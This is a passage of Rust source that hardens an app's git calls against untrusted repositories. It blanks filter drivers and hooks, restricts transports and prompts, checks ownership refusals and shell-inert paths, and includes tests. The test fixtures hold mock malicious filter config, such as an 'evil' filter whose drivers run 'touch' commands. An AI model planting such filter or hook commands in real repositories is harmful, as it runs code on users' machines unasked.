        (Some(rest), _) => rest.strip_suffix('\''),
        (None, Some(rest)) => rest.strip_suffix("' is owned by someone else)"),
        (None, None) => return None,
    };
    // The hint is the first line after git's "call:" line that is not blank.
    let hint = lines
        .by_ref()
        .find(|line| line.trim() == "To add an exception for this directory, call:")
        .and_then(|_| lines.map(str::trim).find(|line| !line.is_empty()))
        .filter(|line| line.starts_with(SAFE_DIRECTORY_COMMAND));
    Some(OwnershipRefusal { path, hint })
}

/// Whether `path` is safe to show and to paste into any shell: ASCII letters,
/// digits, spaces and `/ . _ ~ @ + , = : -`. Leaves out quotes, `& ; | $ %`,
/// brackets, control characters and every non-ASCII character, which
/// includes the invisible ones that can make shown text differ from copied
/// text.
fn is_shell_inert_path(path: &str) -> bool {
    !path.is_empty()
        && path.chars().all(|c| {
            c.is_ascii_alphanumeric() || matches!(c, ' ' | '/' | '.' | '_' | '~' | '@' | '+' | ',' | '=' | ':' | '-')
        })
}

/// Whether git's `hint` adds exactly `path`. git quotes the argument in
/// single quotes (2.36 to 2.3x leave it bare), and on Windows writes a UNC
/// path as `%(prefix)/` followed by the path. A bare argument with a space
/// would be split by the shell, so it does not count.
fn hint_names(hint: &str, path: &str) -> bool {
    let Some(arg) = hint.strip_prefix(SAFE_DIRECTORY_COMMAND) else {
        return false;
    };
    let quoted = arg.len() >= 2 && arg.starts_with('\'') && arg.ends_with('\'');
    let value = if quoted { &arg[1..arg.len() - 1] } else { arg };
    if !quoted && value.contains(' ') {
        return false;
    }
    value.strip_prefix("%(prefix)/").unwrap_or(value) == path
}

/// Where git's refused folder sits relative to the project folder.
#[derive(Debug, PartialEq, Eq)]
enum FolderRelation {
    Same,
    /// The refused folder holds the project folder, as for a project inside
    /// a larger repository.
    Parent,
    Other,
}

/// How git's `refused` path, written with `/`, relates to the folder `dir`.
/// Windows paths are compared without case, in plain form. A path git
/// resolved through a link is compared with `dir` resolved too.
fn folder_relation(refused: &str, dir: &Path) -> FolderRelation {
    let refused = comparable_path(refused);
    let resolved = dir.canonicalize().ok();
    let candidates: Vec<String> = [Some(dir), resolved.as_deref()]
        .into_iter()
        .flatten()
        .filter_map(Path::to_str)
        .map(comparable_path)
        .collect();
    if candidates.contains(&refused) {
        return FolderRelation::Same;
    }
    let prefix = if refused.ends_with('/') { refused.clone() } else { format!("{refused}/") };
    if candidates.iter().any(|candidate| candidate.starts_with(&prefix)) {
        FolderRelation::Parent
    } else {
        FolderRelation::Other
    }
}

/// `path` in one form for comparing: plain Windows form, `/` separators on
/// Windows, no trailing `/` except for `/` itself, and no case on Windows.
fn comparable_path(path: &str) -> String {
    // A long verbatim path has no plain form git can be given, but git still
    // reports it without the prefix.
    let plain = plain_windows_path(path).unwrap_or_else(|| {
        if let Some(unc) = path.strip_prefix(r"\\?\UNC\") {
            format!(r"\\{unc}")
        } else {
            path.strip_prefix(r"\\?\").unwrap_or(path).to_string()
        }
    });
    let slashed = if cfg!(windows) { plain.replace('\\', "/") } else { plain };
    let trimmed = slashed.trim_end_matches('/');
    let trimmed = if trimmed.is_empty() { "/" } else { trimmed };
    if cfg!(windows) {
        trimmed.to_lowercase()
    } else {
        trimmed.to_string()
    }
}

/// Whether git's `path` is a filesystem, drive or share root: `/`, `C:/`,
/// or `//server/share`. A repository there holds every folder below it, so
/// Automatic never offers to trust one.
fn is_root_folder(path: &str) -> bool {
    let path = path.replace('\\', "/");
    let path = path.trim_end_matches('/');
    if path.is_empty() {
        return true;
    }
    let bytes = path.as_bytes();
    if bytes.len() == 2 && bytes[0].is_ascii_alphabetic() && bytes[1] == b':' {
        return true;
    }
    if let Some(unc) = path.strip_prefix("//") {
        return unc.split('/').filter(|part| !part.is_empty()).count() <= 2;
    }
    false
}

/// A [`Command`] for `program` that opens no console window on Windows. For
/// git calls outside the hardened builders, such as clones of sources the
/// user added, and for every other program the app starts that the user
/// should not see: tool lookups, the `claude` CLI, editor launchers, dev
/// servers. Only a launch meant to show the user a window, such as opening a
/// terminal, uses a plain [`Command`].
pub(crate) fn console_free_command<S: AsRef<std::ffi::OsStr>>(program: S) -> Command {
    let mut command = Command::new(program);
    hide_console_window(&mut command);
    command
}

/// Stop a git process from opening a console window. Automatic's Windows
/// build has no console, so Windows gives each console program it starts a
/// new window of its own. The Summary runs git each time the app regains
/// focus, and each window takes focus, so they would keep coming.
pub(crate) fn hide_console_window(command: &mut Command) {
    #[cfg(windows)]
    {
        use std::os::windows::process::CommandExt;
        /// `CREATE_NO_WINDOW` from the Windows process-creation flags.
        const CREATE_NO_WINDOW: u32 = 0x0800_0000;
        command.creation_flags(CREATE_NO_WINDOW);
    }
    #[cfg(not(windows))]
    let _ = command;
}

/// The `-c` settings, environment and filter overrides every command gets.
/// `extra` holds further `GIT_CONFIG_*` entries, set after the filters.
fn hardened_command(
    git: &GitInstall,
    config: &RepoConfig,
    first_index: usize,
    extra: &[(String, String)],
) -> Result<Command, String> {
    let mut command = Command::new(&git.path);
    hide_console_window(&mut command);
    command
        .arg("--no-pager")
        .args(["-c", "protocol.allow=never"])
        .args(["-c", "core.sshCommand=false"])
        // Empty, not `false`: before git 2.36 the value is a hook path, and
        // `false` would be run as a program. An empty value is no hook on old
        // git and boolean false on new git.
        .args(["-c", "core.fsmonitor="])
        .args(["-c", "core.quotePath=false"])
        .args(["-c", "color.ui=false"])
        .args(["-c", "log.showSignature=false"])
        // Callers match error text, so it must not be translated.
        .env("LC_ALL", "C")
        .env("GIT_OPTIONAL_LOCKS", "0")
        .env("GIT_NO_LAZY_FETCH", "1")
        // An allow-list that overrides every `protocol.*` setting, including
        // a per-protocol `protocol.<name>.allow` in the repository's config,
        // which `protocol.allow=never` does not. Works on old git too.
        .env("GIT_ALLOW_PROTOCOL", "none")
        // `git config` would read only this file and miss the filters, so
        // they would not be blanked.
        .env_remove("GIT_CONFIG")
        // git reads this after the `GIT_CONFIG_COUNT` entries, so a filter
        // passed down in it would beat the blank. Our own `-c` arguments are
        // read from the command line.
        .env_remove("GIT_CONFIG_PARAMETERS");

    let mut overrides: Vec<(String, String)> = Vec::new();
    for name in &config.filters {
        for variable in ["clean", "smudge", "process"] {
            overrides.push((format!("filter.{name}.{variable}"), String::new()));
        }
        overrides.push((format!("filter.{name}.required"), "false".to_string()));
    }
    overrides.extend(extra.iter().cloned());
    let count = first_index
        .checked_add(overrides.len())
        .filter(|count| *count <= MAX_CONFIG_ENTRIES)
        .ok_or_else(|| {
            format!(
                "GIT_CONFIG_COUNT is set to {first_index}, which leaves no room for the settings \
                 that keep git filters off. Unset it to run git safely."
            )
        })?;
    command.env("GIT_CONFIG_COUNT", count.to_string());
    for (offset, (key, value)) in overrides.iter().enumerate() {
        let index = first_index + offset;
        command
            .env(format!("GIT_CONFIG_KEY_{index}"), key)
            .env(format!("GIT_CONFIG_VALUE_{index}"), value);
    }
    Ok(command)
}

// ── Fetching from an untrusted remote ─────────────────────────────────────────

/// A `git clone` for a remote repository Automatic does not trust, such as a
/// GitHub skill repository. See [`remote_fetch_base`]. The caller adds the
/// clone arguments.
pub(crate) fn remote_clone_command(git: &GitInstall, protocol: &str) -> Result<Command, String> {
    remote_fetch_base(git, &RepoConfig::default(), protocol)
}

/// A git command for `dir`, a fresh partial clone made by
/// [`remote_clone_command`], that may still fetch missing objects from its
/// origin over `protocol`. `config` names the filters to blank, read with
/// [`REPO_CONFIG_ARGS`] through a builder with a default [`RepoConfig`].
pub(crate) fn remote_clone_dir_command(
    git: &GitInstall,
    dir: &Path,
    config: &RepoConfig,
    protocol: &str,
) -> Result<Command, String> {
    let mut command = remote_fetch_base(git, config, protocol)?;
    command.arg("-C").arg(git_dir_arg(dir));
    Ok(command)
}

/// The shared base of the remote fetch builders. Unlike [`git_command`] it
/// lets git reach the network, which a partial clone needs to fetch file
/// contents, but only over `protocol` (`https` for GitHub). Everything else
/// that could run another program is off:
///
/// - Every filter `config` names is blanked, and so is Git LFS whether or
///   not it is configured, with `GIT_LFS_SKIP_SMUDGE` set as well, so a
///   checkout never runs a smudge filter or downloads LFS objects.
/// - `core.fsmonitor` is empty and `core.sshCommand` is a no-op.
/// - Variables a calling git process sets are removed, and inherited
///   `GIT_CONFIG_*` entries are dropped, as in [`isolated_git_command`].
///
/// Fails on a git older than 2.31, which would ignore the filter blanks, and
/// on a filter name that is not valid UTF-8.
fn remote_fetch_base(
    git: &GitInstall,
    config: &RepoConfig,
    protocol: &str,
) -> Result<Command, String> {
    if git.version < MIN_VERSION_CONFIG_ENV {
        return Err(format!(
            "Fetching a skill repository safely needs git {MIN_VERSION_CONFIG_ENV} or later, \
             and git {} is installed. Update git to install skills from GitHub.",
            git.version
        ));
    }
    if config.non_utf8_filter {
        return Err("A git filter has a name that is not valid UTF-8, so Automatic cannot turn \
                    it off. Rename that filter in your git config to install skills from GitHub."
            .to_string());
    }
    let mut command = Command::new(&git.path);
    hide_console_window(&mut command);
    command
        .arg("--no-pager")
        .args(["-c", "core.sshCommand=false"])
        // Empty, not `false`, as in `hardened_command`.
        .args(["-c", "core.fsmonitor="])
        .args(["-c", "core.quotePath=false"])
        // Match paths byte for byte. A clone on a case-insensitive file
        // system sets `core.ignorecase`, which would let a sparse-checkout
        // pattern pick up `Foo/` for `foo/`, and `core.precomposeunicode`
        // would rewrite names read back from disk.
        .args(["-c", "core.ignorecase=false"])
        .args(["-c", "core.precomposeunicode=false"])
        // Check files out byte for byte, so hashes match the blobs: no line
        // ending conversion, and attributes (`eol`, `ident`,
        // `working-tree-encoding`) read from the empty tree instead of the
        // repository. `attr.tree` needs git 2.42; callers re-check the bytes
        // for older git.
        .args(["-c", "core.autocrlf=false"])
        .args(["-c", "core.eol=lf"])
        .args(["-c", &format!("attr.tree={EMPTY_TREE_SHA1}")])
        // A missing or private repository answers 401. No prompt, askpass
        // program or credential helper may run for it.
        .args(["-c", "credential.helper="])
        .env("GIT_ASKPASS", "")
        .env("GIT_TERMINAL_PROMPT", "0")
        .env_remove("SSH_ASKPASS")
        .env("LC_ALL", "C")
        .env("GIT_ALLOW_PROTOCOL", protocol)
        .env("GIT_LFS_SKIP_SMUDGE", "1");
    for variable in CALLER_VARIABLES {
        command.env_remove(variable);
    }

    let mut filters: Vec<&str> = config.filters.iter().map(String::as_str).collect();
    if !filters.contains(&"lfs") {
        filters.push("lfs");
    }
    let mut overrides: Vec<(String, String)> = Vec::new();
    for name in filters {
        for variable in ["clean", "smudge", "process"] {
            overrides.push((format!("filter.{name}.{variable}"), String::new()));
        }
        overrides.push((format!("filter.{name}.required"), "false".to_string()));
    }
    // Numbered from 0, so inherited entries past ours are not read.
    command.env("GIT_CONFIG_COUNT", overrides.len().to_string());
    for (index, (key, value)) in overrides.iter().enumerate() {
        command
            .env(format!("GIT_CONFIG_KEY_{index}"), key)
            .env(format!("GIT_CONFIG_VALUE_{index}"), value);
    }
    Ok(command)
}

/// Refuse a git too old to run [`REPO_CONFIG_ARGS`]. `purpose` ends the
/// message's last sentence, "Update git to ...".
pub(crate) fn check_git_reads_repo_config(version: GitVersion, purpose: &str) -> Result<(), String> {
    if version < MIN_VERSION_SHOW_SCOPE {
        return Err(format!(
            "Reading this repository's git config safely needs git {MIN_VERSION_SHOW_SCOPE} or \
             later, and git {version} is installed. Update git to {purpose}."
        ));
    }
    Ok(())
}

/// Refuse a repository whose protection this git would silently ignore.
/// `purpose` ends the message's last sentence, "Update git to ...".
pub(crate) fn check_git_supports(
    config: &RepoConfig,
    version: GitVersion,
    purpose: &str,
) -> Result<(), String> {
    if config.non_utf8_filter {
        return Err(format!(
            "A git filter has a name that is not valid UTF-8, so Automatic cannot turn it off. \
             Rename that filter, in your git config or in this repository's, to {purpose}."
        ));
    }
    if !config.filters.is_empty() && version < MIN_VERSION_CONFIG_ENV {
        return Err(format!(
            "Git filters are set in your git config or in this repository's. Reading the \
             repository safely needs git \
             {MIN_VERSION_CONFIG_ENV} or later, and git {version} is installed. Update git to {purpose}."
        ));
    }
    if config.partial_clone && version < MIN_VERSION_NO_LAZY_FETCH {
        return Err(format!(
            "This repository is a partial clone. Reading it without fetching needs git \
             {MIN_VERSION_NO_LAZY_FETCH} or later, and git {version} is installed. Update git to {purpose}."
        ));
    }
    Ok(())
}

/// The first git with `git merge-tree --write-tree`, which checks a merge
/// for conflicts without touching a checkout.
const MIN_VERSION_MERGE_TREE: GitVersion = GitVersion(2, 38);

/// Refuse a git too old for `git merge-tree --write-tree`. `purpose` ends
/// the message's last sentence.
pub(crate) fn check_git_merge_tree(version: GitVersion, purpose: &str) -> Result<(), String> {
    if version < MIN_VERSION_MERGE_TREE {
        return Err(format!(
            "Checking a merge for conflicts needs git {MIN_VERSION_MERGE_TREE} or later, and git \
             {version} is installed. Update git to {purpose}."
        ));
    }
    Ok(())
}

/// Refuse a git or repository [`commit_command`] cannot protect: git before
/// 2.31 ignores the `GIT_CONFIG_*` entries that turn hooks off, and a hook
/// whose name is not valid UTF-8 cannot be named in one. `purpose` ends the
/// message's last sentence.
pub(crate) fn check_git_commits(
    config: &RepoConfig,
    version: GitVersion,
    purpose: &str,
) -> Result<(), String> {
    if version < MIN_VERSION_CONFIG_ENV {
        return Err(format!(
            "Committing without running the repository's hooks needs git \
             {MIN_VERSION_CONFIG_ENV} or later, and git {version} is installed. Update git to \
             {purpose}."
        ));
    }
    if config.non_utf8_hook {
        return Err(format!(
            "A git hook has a name that is not valid UTF-8, so Automatic cannot turn it off. \
             Rename that hook, in your git config or in this repository's, to {purpose}."
        ));
    }
    Ok(())
}

/// Read the git config of the repository at `dir` with `install`, and refuse
/// a repository whose protections this git cannot apply. Every later command
/// for `dir` runs through [`isolated_git_command`] with the returned config.
/// `purpose` ends the "Update git to ..." sentence of a refusal.
pub(crate) fn read_checked_repo_config(
    install: &GitInstall,
    dir: &Path,
    purpose: &str,
) -> Result<RepoConfig, String> {
    read_checked_config(install, dir, purpose, false)
}

/// [`read_checked_repo_config`] for the git folder `dir` read as a bare
/// repository, with [`isolated_bare_git_command`]. A submodule repository
/// inside a worktree's git folder names a working folder that may be gone,
/// and git refuses to start in it unless told the repository is bare.
pub(crate) fn read_checked_bare_repo_config(
    install: &GitInstall,
    dir: &Path,
    purpose: &str,
) -> Result<RepoConfig, String> {
    read_checked_config(install, dir, purpose, true)
}

/// [`isolated_git_command`] that reads the git folder `dir` as a bare
/// repository, so git never looks for its working folder. For reads only.
pub(crate) fn isolated_bare_git_command(
    git: &GitInstall,
    dir: &Path,
    config: &RepoConfig,
) -> Result<Command, String> {
    let mut command = isolated_git_command(git, dir, config)?;
    command.arg("--bare");
    Ok(command)
}

fn read_checked_config(
    install: &GitInstall,
    dir: &Path,
    purpose: &str,
    bare: bool,
) -> Result<RepoConfig, String> {
    check_git_reads_repo_config(install.version, purpose)?;
    let mut command = if bare {
        isolated_bare_git_command(install, dir, &RepoConfig::default())?
    } else {
        isolated_git_command(install, dir, &RepoConfig::default())?
    };
    let output = command
        .args(REPO_CONFIG_ARGS)
        .output()
        .map_err(|e| format!("Cannot run git in {}: {}", dir.display(), e))?;
    // `git config --get-regexp` exits 1 when nothing matches.
    if !output.status.success() && output.status.code() != Some(1) {
        let stderr = String::from_utf8_lossy(&output.stderr);
        if let Some(message) = unsafe_ownership_message(&stderr, dir) {
            return Err(message);
        }
        return Err(format!(
            "git config failed in {}: {}",
            dir.display(),
            stderr.trim()
        ));
    }
    let config = parse_repo_config(&output.stdout);
    check_git_supports(&config, install.version, purpose)?;
    Ok(config)
}

// ── Finding git ───────────────────────────────────────────────────────────────

/// The installed git, checked once per run. `None` when there is no usable
/// git.
///
/// On macOS, `/usr/bin/git` is a stub when the Command Line Tools are
/// missing, and running it opens the system's install dialog. The Summary
/// reloads on every window focus, so that dialog would keep returning. The
/// stub is used only when `xcode-select -p` finds a developer directory,
/// which opens nothing. Installing git while the app runs takes effect on
/// the next launch.
pub(crate) fn git_install() -> Option<&'static GitInstall> {
    static INSTALL: OnceLock<Option<GitInstall>> = OnceLock::new();
    INSTALL.get_or_init(detect_git).as_ref()
}

#[cfg(test)]
pub(crate) fn git_available() -> bool {
    git_install().is_some()
}

#[cfg(test)]
impl GitVersion {
    pub(crate) fn new(major: u32, minor: u32) -> Self {
        Self(major, minor)
    }
}

#[cfg(all(test, unix))]
impl GitInstall {
    /// This git, run through a script in `dir` that points
    /// `GIT_CONFIG_GLOBAL` at `global`, as the user's own global config
    /// would be. The test's own process environment is left alone. `None`
    /// when this git cannot read `key` from that file: git reads
    /// `GIT_CONFIG_GLOBAL` only from 2.32, and a test would then prove
    /// nothing.
    /// This git, run through a script in `dir` that makes it treat every
    /// repository as owned by another user, as git for Windows does with a
    /// WSL folder. `None` when this git does not refuse `repo` that way:
    /// git honours `GIT_TEST_ASSUME_DIFFERENT_OWNER` only from 2.36.
    pub(crate) fn assuming_another_owner(&self, dir: &Path, repo: &Path) -> Option<Self> {
        use std::os::unix::fs::PermissionsExt;
        let wrapper = dir.join("git-another-owner");
        let script = format!(
            "#!/bin/sh\nGIT_TEST_ASSUME_DIFFERENT_OWNER=1\nexport GIT_TEST_ASSUME_DIFFERENT_OWNER\nexec {} \"$@\"\n",
            shell_quote(&self.path)
        );
        std::fs::write(&wrapper, script).unwrap();
        std::fs::set_permissions(&wrapper, std::fs::Permissions::from_mode(0o755)).unwrap();
        let output = Command::new(&wrapper)
            .args(["rev-parse", "--git-dir"])
            .current_dir(repo)
            .env("LC_ALL", "C")
            .output()
            .ok()?;
        let refused = !output.status.success()
            && String::from_utf8_lossy(&output.stderr).contains("detected dubious ownership");
        refused.then_some(Self {
            path: wrapper,
            version: self.version,
        })
    }

    pub(crate) fn with_global_config(&self, dir: &Path, global: &Path, key: &str) -> Option<Self> {
        use std::os::unix::fs::PermissionsExt;
        let wrapper = dir.join("git-with-global-config");
        let script = format!(
            "#!/bin/sh\nGIT_CONFIG_GLOBAL={}\nexport GIT_CONFIG_GLOBAL\nexec {} \"$@\"\n",
            shell_quote(global),
            shell_quote(&self.path)
        );
        std::fs::write(&wrapper, script).unwrap();
        std::fs::set_permissions(&wrapper, std::fs::Permissions::from_mode(0o755)).unwrap();
        let reads = Command::new(&wrapper)
            .args(["config", "--global", "--get", key])
            .output()
            .is_ok_and(|output| output.status.success());
        reads.then_some(Self {
            path: wrapper,
            version: self.version,
        })
    }
}

/// `path` in single quotes for `sh`, with each `'` written as `'\''`.
#[cfg(all(test, unix))]
fn shell_quote(path: &Path) -> String {
    format!("'{}'", path.display().to_string().replace('\'', r"'\''"))
}

#[cfg(test)]
impl GitInstall {
    /// The git program this install runs.
    pub(crate) fn path_for_tests(&self) -> &Path {
        &self.path
    }

    /// This install's version, run from `path`, such as a wrapper script
    /// that counts calls.
    pub(crate) fn at_path(&self, path: &Path) -> Self {
        Self {
            path: path.to_path_buf(),
            version: self.version,
        }
    }

    /// This git, reporting `version` instead of its own.
    pub(crate) fn with_version(&self, version: GitVersion) -> Self {
        Self {
            path: self.path.clone(),
            version,
        }
    }
}

fn detect_git() -> Option<GitInstall> {
    let name = if cfg!(windows) { "git.exe" } else { "git" };
    let path = find_on_path(name)?;
    if cfg!(target_os = "macos") && path == Path::new("/usr/bin/git") && !xcode_tools_installed() {
        return None;
    }
    let mut command = Command::new(&path);
    hide_console_window(&mut command);
    let output = command
        .arg("--version")
        .env("LC_ALL", "C")
        .stdin(std::process::Stdio::null())
        .stderr(std::process::Stdio::null())
        .output()
        .ok()?;
    if !output.status.success() {
        return None;
    }
    let version = parse_git_version(&String::from_utf8_lossy(&output.stdout))?;
    Some(GitInstall { path, version })
}

/// The version in `git --version` output, such as
/// `git version 2.39.5 (Apple Git-154)` or `git version 2.45.1.windows.1`.
fn parse_git_version(text: &str) -> Option<GitVersion> {
    let number = text.trim().strip_prefix("git version ")?;
    let mut parts = number.split(|c: char| !c.is_ascii_digit());
    let major = parts.next()?.parse().ok()?;
    let minor = parts.next()?.parse().ok()?;
    Some(GitVersion(major, minor))
}

fn xcode_tools_installed() -> bool {
    console_free_command("/usr/bin/xcode-select")
        .arg("-p")
        .stdin(std::process::Stdio::null())
        .stdout(std::process::Stdio::null())
        .stderr(std::process::Stdio::null())
        .status()
        .map(|s| s.success())
        .unwrap_or(false)
}

/// The first `name` on PATH that can be run, as `Command::new(name)` finds it.
fn find_on_path(name: &str) -> Option<PathBuf> {
    find_in(&std::env::var_os("PATH")?, name)
}

/// The first `name` in the folders of `path_value`, a PATH-style list.
/// Folders that are not absolute are skipped, an empty entry and `.`
/// included. A relative result would resolve against the child's working
/// folder, and some commands run git inside the untrusted project.
fn find_in(path_value: &std::ffi::OsStr, name: &str) -> Option<PathBuf> {
    std::env::split_paths(path_value)
        .filter(|dir| dir.is_absolute())
        .map(|dir| dir.join(name))
        .find(|candidate| is_executable_file(candidate))
}

#[cfg(unix)]
fn is_executable_file(path: &Path) -> bool {
    use std::os::unix::fs::PermissionsExt;
    std::fs::metadata(path)
        .map(|m| m.is_file() && m.permissions().mode() & 0o111 != 0)
        .unwrap_or(false)
}

#[cfg(not(unix))]
fn is_executable_file(path: &Path) -> bool {
    path.is_file()
}

#[cfg(test)]
mod tests {
    use super::*;
    use std::ffi::OsStr;

    #[test]
    fn network_actions_allow_only_plain_transports_and_never_prompt() {
        let Some(git) = git_install() else { return };
        let command = trusted_network_command(git, Path::new("/repo"), &[]);
        let removed = |name: &str| command.get_envs().any(|(k, v)| k == name && v.is_none());
        let set = |name: &str| {
            command
                .get_envs()
                .find(|(k, _)| *k == name)
                .and_then(|(_, v)| v.map(|v| v.to_string_lossy().into_owned()))
        };
        for variable in CALLER_VARIABLES {
            assert!(removed(variable), "{} is removed", variable);
        }
        for variable in ["GIT_CONFIG_COUNT", "GIT_ASKPASS", "SSH_ASKPASS", "SSH_ASKPASS_REQUIRE", "GIT_NO_LAZY_FETCH"] {
            assert!(removed(variable), "{} is removed", variable);
        }
        assert_eq!(set("GIT_ALLOW_PROTOCOL").as_deref(), Some("https:http:ssh:git:file"));
        assert!(!NETWORK_PROTOCOLS.split(':').any(|p| p == "ext" || p == "fd"));
        assert_eq!(set("GIT_TERMINAL_PROMPT").as_deref(), Some("0"));
        assert_eq!(set("GIT_EDITOR").as_deref(), Some("false"));
        let args: Vec<String> = command.get_args().map(|a| a.to_string_lossy().into_owned()).collect();
        assert_eq!(
            args,
            ["--no-pager", "-c", "core.editor=false", "-c", "sequence.editor=false", "-c", "submodule.recurse=false", "-C", "/repo"]
        );
        let quiet = trusted_network_command_without_hooks(git, Path::new("/repo"), &RepoConfig::default(), &[]).unwrap();
        assert!(quiet.get_envs().any(|(k, v)| k == "GIT_CONFIG_KEY_0" && v == Some(OsStr::new("core.hooksPath"))));
    }

    #[test]
    fn trusted_writes_keep_user_config_but_cut_off_callers_and_editors() {
        let Some(git) = git_install() else { return };
        let command = trusted_write_command(git, Path::new("/repo"), &[]);
        let removed = |name: &str| command.get_envs().any(|(k, v)| k == name && v.is_none());
        for variable in CALLER_VARIABLES {
            assert!(removed(variable), "{} is removed", variable);
        }
        assert!(removed("GIT_CONFIG_COUNT"));
        let set = |name: &str| {
            command
                .get_envs()
                .find(|(k, _)| *k == name)
                .and_then(|(_, v)| v.map(|v| v.to_string_lossy().into_owned()))
        };
        assert_eq!(set("GIT_EDITOR").as_deref(), Some("false"));
        assert_eq!(set("GIT_SEQUENCE_EDITOR").as_deref(), Some("false"));
        assert_eq!(set("GIT_TERMINAL_PROMPT").as_deref(), Some("0"));
        // None of the read builder's protections that would turn off the
        // user's own hooks, signing or transports.
        assert_eq!(set("GIT_OPTIONAL_LOCKS"), None);
        // Local writes never reach the network, lazy fetches included.
        assert_eq!(set("GIT_ALLOW_PROTOCOL").as_deref(), Some("none"));
        assert_eq!(set("GIT_NO_LAZY_FETCH").as_deref(), Some("1"));
        let args: Vec<String> = command.get_args().map(|a| a.to_string_lossy().into_owned()).collect();
        assert_eq!(
            args,
            [
                "--no-pager",
                "-c",
                "core.editor=false",
                "-c",
                "sequence.editor=false",
                "-c",
                "submodule.recurse=false",
                "-c",
                "protocol.allow=never",
                "-C",
                "/repo"
            ]
        );
        let quiet = trusted_write_command_without_hooks(git, Path::new("/repo"), &RepoConfig::default(), &[("core.fsmonitor".into(), String::new())]).unwrap();
        let envs: std::collections::HashMap<String, String> = quiet
            .get_envs()
            .filter_map(|(k, v)| Some((k.to_string_lossy().into_owned(), v?.to_string_lossy().into_owned())))
            .collect();
        let count: usize = envs["GIT_CONFIG_COUNT"].parse().unwrap();
        let pairs: Vec<(&String, &String)> = (0..count)
            .map(|i| (&envs[&format!("GIT_CONFIG_KEY_{i}")], &envs[&format!("GIT_CONFIG_VALUE_{i}")]))
            .collect();
        assert!(pairs.iter().any(|(k, v)| *k == "core.hooksPath" && **v == git.path.to_string_lossy()));
        assert!(pairs.iter().any(|(k, v)| *k == "hook.post-checkout.enabled" && *v == "false"));
        assert!(pairs.iter().any(|(k, v)| *k == "core.fsmonitor" && v.is_empty()), "extra entries are kept");
        assert!(check_git_writes(GitVersion(2, 30), "x").is_err());
        assert!(check_git_writes(GitVersion(2, 31), "x").is_ok());
    }

    #[test]
    fn remote_fetch_commands_blank_lfs_and_allow_one_protocol() {
        let Some(git) = git_install() else { return };
        let command = remote_clone_command(git, "https").expect("builder");
        let envs: std::collections::HashMap<String, String> = command
            .get_envs()
            .filter_map(|(k, v)| {
                Some((k.to_string_lossy().into_owned(), v?.to_string_lossy().into_owned()))
            })
            .collect();
        assert_eq!(envs["GIT_ALLOW_PROTOCOL"], "https");
        assert_eq!(envs["GIT_LFS_SKIP_SMUDGE"], "1");
        let count: usize = envs["GIT_CONFIG_COUNT"].parse().unwrap();
        let blanked: Vec<(&String, &String)> = (0..count)
            .map(|i| (&envs[&format!("GIT_CONFIG_KEY_{i}")], &envs[&format!("GIT_CONFIG_VALUE_{i}")]))
            .collect();
        assert!(blanked.iter().any(|(k, v)| *k == "filter.lfs.smudge" && v.is_empty()));
        assert!(blanked.iter().any(|(k, v)| *k == "filter.lfs.process" && v.is_empty()));
        assert!(blanked.iter().any(|(k, v)| *k == "filter.lfs.required" && *v == "false"));
        assert_eq!(envs["GIT_ASKPASS"], "");
        assert!(command
            .get_envs()
            .any(|(k, v)| k == "SSH_ASKPASS" && v.is_none()));
        let args: Vec<String> =
            command.get_args().map(|a| a.to_string_lossy().into_owned()).collect();
        for setting in [
            "credential.helper=",
            "core.autocrlf=false",
            "core.eol=lf",
            "attr.tree=4b825dc642cb6eb9a060e54bf8d69288fbee4904",
            "core.ignorecase=false",
        ] {
            assert!(args.iter().any(|a| a == setting), "missing {setting}");
        }
    }

    #[test]
    fn repo_config_keeps_filters_from_every_scope() {
        let out = b"system\0filter.sys.smudge\ntouch s\0\
global\0filter.lfs.clean\ngit-lfs clean -- %f\0\
local\0filter.evil.clean\ntouch x\0\
local\0filter.evil.process\ntouch y\0\
local\0filter.inc.luded=x.smudge\ntouch z\0\
worktree\0filter.wt.clean\ntouch w\0\
command\0filter.cmd.clean\ntouch c\0";
        let config = parse_repo_config(out);
        assert_eq!(config.filters, vec!["sys", "lfs", "evil", "inc.luded=x", "wt", "cmd"]);
        assert!(!config.partial_clone);
    }

    #[test]
    fn repo_config_keeps_an_empty_filter_name() {
        let config = parse_repo_config(b"local\0filter..clean\ntouch x\0local\0filter.clean\nx\0");
        // `filter.clean` has no driver name, so it is no filter at all.
        assert_eq!(config.filters, vec![""]);
        assert!(!config.non_utf8_filter);
    }

    #[test]
    fn repo_config_flags_a_filter_name_that_is_not_utf8() {
        let config = parse_repo_config(b"local\0filter.ev\xffil.clean\ntouch x\0local\0filter.ok.clean\nx\0");
        assert!(config.non_utf8_filter);
        assert_eq!(config.filters, vec!["ok"]);
        // A global filter counts as much as the repository's own.
        let config = parse_repo_config(b"global\0filter.\xff.clean\nx\0");
        assert!(config.non_utf8_filter);
        // A value that is not UTF-8 is not a name.
        let config = parse_repo_config(b"local\0filter.ok.clean\n\xff\0");
        assert!(!config.non_utf8_filter);
    }

    #[test]
    fn repo_config_detects_a_partial_clone() {
        let config = parse_repo_config(b"local\0remote.origin.promisor\ntrue\0");
        assert!(config.partial_clone);
        let config = parse_repo_config(b"local\0extensions.partialclone\norigin\0");
        assert!(config.partial_clone);
        // Any value counts, failing safe: the cost is only hidden line counts.
        let config = parse_repo_config(b"local\0remote.origin.promisor\nfalse\0");
        assert!(config.partial_clone);
        // A key with no value is printed with no line feed after it.
        let config = parse_repo_config(b"local\0remote.origin.promisor\0");
        assert!(config.partial_clone);
        let config = parse_repo_config(b"global\0remote.origin.promisor\ntrue\0");
        assert!(!config.partial_clone);
    }

    #[test]
    fn a_verbatim_path_becomes_plain_when_it_names_the_same_folder() {
        assert_eq!(
            plain_windows_path(r"\\?\UNC\wsl.localhost\Ubuntu-24.04\home\me\nra.all").as_deref(),
            Some(r"\\wsl.localhost\Ubuntu-24.04\home\me\nra.all")
        );
        assert_eq!(plain_windows_path(r"\\?\C:\work\app").as_deref(), Some(r"C:\work\app"));
        assert_eq!(plain_windows_path(r"\\?\C:\work\app\").as_deref(), Some(r"C:\work\app"));
        assert_eq!(plain_windows_path(r"\\?\C:\").as_deref(), Some(r"C:\"));
        assert_eq!(plain_windows_path(r"\\?\UNC\server\share").as_deref(), Some(r"\\server\share"));
        assert_eq!(plain_windows_path(r"\\?\UNC\wsl$\Ubuntu\x").as_deref(), Some(r"\\wsl$\Ubuntu\x"));
    }

    #[test]
    fn a_verbatim_path_keeps_its_prefix_when_the_plain_form_differs() {
        for path in [
            r"\\?\C:",                         // would mean drive C's current folder
            r"\\?\C:\work\trailing.",          // Windows drops a trailing dot
            r"\\?\C:\work\trailing ",          // and a trailing space
            r"\\?\C:\work\nul",                // a device name
            r"\\?\C:\work\COM1.txt",           // with an extension too
